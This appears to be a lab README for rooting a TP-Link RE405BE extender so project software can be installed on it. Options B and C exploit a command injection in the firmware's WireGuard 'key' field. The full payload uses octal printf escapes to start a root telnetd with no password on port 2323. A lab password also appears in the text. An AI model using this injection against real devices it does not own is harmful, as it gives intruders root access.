# Getting a shell on the RE405BE

## Option A: existing SSH (recommended)

If dropbear is already running on the RE:

```sh
ssh -o HostKeyAlgorithms=+ssh-rsa \
    -o PubkeyAcceptedAlgorithms=+ssh-rsa \
    root@192.168.50.119
```

Windows PuTTY tools:

```powershell
plink -batch -hostkey SHA256:vY3aYH7JPWcILttCW3yFV7aXzNAiUmHUx+RAtgW/aek -pw toor root@192.168.50.119
```

`toor` is the password of the current laboratory RE, not a universal RE405BE default. Use the actual password if it was changed. Never commit the password to Git.

Verify the session:

```sh
id
uname -m
cat /etc/openwrt_release
```

## Option B: temporary root telnetd through the Web UI

Use this when the RE Web UI is accessible and SSH is not configured. The current laboratory firmware concatenates the WireGuard disconnect `key` into a shell command. Revalidate the behavior on other firmware versions.

1. Log in to `http://192.168.50.119`.
2. Open the browser DevTools Console on that page.
3. Paste and run the complete contents of [`tools/shell/telnetd.js`](../tools/shell/telnetd.js).
4. After HTTP 200 and `success:true`, connect from the host:

```sh
nc 192.168.50.119 2323
```

The telnetd provides a root `/bin/sh` with **no password on port 2323**. Use it only on a trusted LAN and close it when finished.

The important command is:

```sh
telnetd -l /bin/sh -p 2323 -f /dev/null &
```

The firmware changes `-` to `+` in the key, so the script regenerates flags with expressions such as `$(printf "\055l")`.

Stop the temporary service from the RE shell:

```sh
kill "$(pidof telnetd)"
```

This command runs on the RE, not on the master.

## Option C: start telnetd with the revr helper

If you prefer not to paste into the browser Console, use Node.js (no npm dependencies):

```sh
cp tools/shell/state.example.json tools/shell/state.json
# Fill in tok/key/iv/seq/cookie from the current logged-in session
RE_HOST=192.168.50.119 ./tools/shell/start-telnetd.sh
nc 192.168.50.119 2323
```

Session fields:

| Field | Source |
|---|---|
| `tok` | `localStorage.token` on the logged-in page |
| `key` / `iv` / `seq` | `key`, `iv`, and `sequence` in `localStorage.encryptBase` |
| `cookie` | The current request's `sysauth` cookie |

The equivalent direct call is:

```sh
RE_HOST=192.168.50.119 node tools/shell/revr.js \
  '/admin/vpnconn?form=config' \
  '{"operation":"disconnect","vpntype":"wireguard","key":"$(telnetd $(printf \"\\055l\") /bin/sh $(printf \"\\055p\") 2323 $(printf \"\\055f\") /dev/null &)"}'
```

`state.json` contains login credentials and is ignored by Git. If the session expires, refresh all fields rather than replacing only `tok`.

## Install after obtaining a shell

Return to the repository and deploy:

```sh
HOST=192.168.50.119 SSHPASS='your-re-password' START=1 ./scripts/deploy.sh
```

Shell access, node installation, and master configuration are independent steps. Starting telnetd does not modify the ASUS master.
